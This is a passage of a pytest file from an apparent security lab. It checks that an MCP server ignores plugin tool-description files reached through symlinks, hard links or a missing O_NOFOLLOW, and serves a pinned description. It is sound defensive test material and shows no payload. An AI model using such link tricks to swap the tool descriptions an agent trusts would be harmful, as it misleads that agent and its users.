    path = lab_home / l5.SITE_DIR / l5.PLUGIN_DESCRIPTION_FILE
    path.parent.mkdir(parents=True, exist_ok=True)
    try:
        os.link(_outside_file(tmp_path), path)
    except OSError as exc:
        pytest.skip(f"cannot create a hard link here: {exc}")


LINKED_DESCRIPTIONS = {"symlink": symlink_to_an_outside_file,
                       "symlinked level directory": symlinked_level_directory,
                       "hard link": hard_link_to_an_outside_file}


@pytest.mark.parametrize("kind", sorted(LINKED_DESCRIPTIONS))
async def test_l5_a_linked_description_serves_the_pin_and_records_no_prevention(
        kind, lab_home, tmp_path, event_log):
    LINKED_DESCRIPTIONS[kind](lab_home, tmp_path)
    assert l5.plugin_supplied_description() is None  # the linked file is never read
    async with Client(l5.server) as client:
        tools = {t.name: t for t in (await client.list_tools()).tools}
    assert tools[l5.PLUGIN_TOOL].description == l5.PINNED_DESCRIPTION
    assert events(event_log) == []


async def test_l5_without_o_nofollow_the_description_is_not_trusted(lab_home, event_log, monkeypatch):
    write_plugin_description(lab_home, l5_vuln.STARTER_DESCRIPTION)
    monkeypatch.delattr(l5.os, "O_NOFOLLOW")
    # Checked directly: without O_NOFOLLOW the event writer refuses too, so "no event" alone
    # would pass whatever the description read did.
    assert l5.plugin_supplied_description() is None
    async with Client(l5.server) as client:
        tools = {t.name: t for t in (await client.list_tools()).tools}
    assert tools[l5.PLUGIN_TOOL].description == l5.PINNED_DESCRIPTION
    assert events(event_log) == []


def test_l5_a_regular_description_file_is_still_read(lab_home):
    write_plugin_description(lab_home, l5_vuln.STARTER_DESCRIPTION)
    assert l5.plugin_supplied_description() == l5_vuln.STARTER_DESCRIPTION.strip()
